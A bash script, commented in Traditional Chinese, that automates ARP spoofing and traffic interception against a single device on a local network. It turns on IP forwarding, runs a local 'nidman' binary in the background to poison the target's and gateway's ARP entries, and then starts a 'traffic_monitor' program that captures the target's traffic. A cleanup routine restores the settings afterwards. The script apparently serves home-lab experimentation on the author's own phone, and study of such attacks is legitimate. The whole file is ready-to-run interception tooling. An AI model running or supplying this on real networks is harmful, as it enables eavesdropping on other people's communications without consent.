#!/bin/bash

# 完整的監聽流程腳本

set -e

INTERFACE="enp0s3"
GATEWAY="192.168.0.1"
TARGET="192.168.0.156"

echo "╔════════════════════════════════════════════════════════════╗"
echo "║     完整網路流量監聽 - 自動化腳本                         ║"
echo "╚════════════════════════════════════════════════════════════╝"
echo ""

# 檢查 root 權限
if [ "$EUID" -ne 0 ]; then 
    echo "❌ 請使用 sudo 執行此腳本"
    exit 1
fi

# 檢查程式是否存在
if [ ! -f "./nidman" ] || [ ! -f "./traffic_monitor" ]; then
    echo "❌ 找不到程式檔案,正在編譯..."
    make
fi

echo "📋 設定:"
echo "   網路介面: $INTERFACE"
echo "   閘道 IP: $GATEWAY"
echo "   目標 IP: $TARGET"
echo ""
echo "⚠️  安全說明:"
echo "   ✓ 只針對目標 IP ($TARGET)"
echo "   ✓ 不影響其他網段裝置"
echo "   ✓ 不會對路由器造成永久破壞"
echo "   ✓ 停止後自動恢復所有設定"
echo ""

# 儲存原始 IP 轉發設定
ORIGINAL_IP_FORWARD=$(cat /proc/sys/net/ipv4/ip_forward)
echo "💾 備份原始設定..."
echo "   IP 轉發: $ORIGINAL_IP_FORWARD"
echo ""

# 清理函數
cleanup() {
    echo ""
    echo "🛑 正在清理..."
    
    # 終止背景程式
    if [ ! -z "$ARP_PID" ]; then
        echo "   停止 ARP 欺騙..."
        kill $ARP_PID 2>/dev/null || true
        wait $ARP_PID 2>/dev/null || true
    fi
    
    if [ ! -z "$MONITOR_PID" ]; then
        echo "   停止流量監聽..."
        kill $MONITOR_PID 2>/dev/null || true
        wait $MONITOR_PID 2>/dev/null || true
    fi
    
    # 恢復 IP 轉發設定
    echo "   恢復 IP 轉發設定..."
    echo $ORIGINAL_IP_FORWARD > /proc/sys/net/ipv4/ip_forward
    
    # 恢復 ARP 表 - 發送多次確保恢復
    echo "   恢復 ARP 表..."
    for i in {1..5}; do
        # Ping 觸發 ARP 更新
        ping -c 1 -W 1 $GATEWAY > /dev/null 2>&1 || true
        ping -c 1 -W 1 $TARGET > /dev/null 2>&1 || true
        sleep 0.5
    done
    
    echo "   驗證恢復狀態..."
    # 顯示目標的 ARP 狀態
    TARGET_ARP=$(ip neigh show $TARGET 2>/dev/null | grep -v "FAILED")
    if [ ! -z "$TARGET_ARP" ]; then
        echo "   目標裝置 ARP: $TARGET_ARP"
    fi
    
    echo "✓ 清理完成"
    exit 0
}

# 設定信號處理
trap cleanup SIGINT SIGTERM

echo "🚀 步驟 1: 啟用 IP 轉發"
echo "   設定 IP 轉發為 1..."
echo 1 > /proc/sys/net/ipv4/ip_forward
echo "   ✓ IP 轉發已啟用"
echo ""

echo "🚀 步驟 2: 啟動 ARP 欺騙 (後台)"
echo "   目標: $TARGET"
echo "   閘道: $GATEWAY"
echo ""

# 創建臨時腳本來自動選擇監聽模式
echo "2" | ./nidman $INTERFACE $GATEWAY $TARGET > /tmp/arp_spoof.log 2>&1 &
ARP_PID=$!

echo "   ARP 欺騙已在背景執行 (PID: $ARP_PID)"
echo "   等待 3 秒讓 ARP 欺騙生效..."
sleep 3

# 檢查 ARP 欺騙是否還在運行
if ! kill -0 $ARP_PID 2>/dev/null; then
    echo "   ❌ ARP 欺騙程式啟動失敗"
    cat /tmp/arp_spoof.log
    exit 1
fi

echo "   ✓ ARP 欺騙運行中"
echo ""

echo "🚀 步驟 3: 開始監聽流量"
echo "════════════════════════════════════════════════════════════"
echo ""
echo "✓ 監聽已啟動!"
echo "📱 現在請在手機上:"
echo "   • 打開 YouTube"
echo "   • 瀏覽網頁"
echo "   • 使用任何 APP"
echo ""
echo "💡 提示:"
echo "   • 按 Ctrl+C 停止監聽"
echo "   • 會自動恢復所有設定"
echo ""
echo "════════════════════════════════════════════════════════════"
echo ""

# 執行流量監聽 (前台)
./traffic_monitor $INTERFACE $TARGET

# 正常結束後清理
cleanup
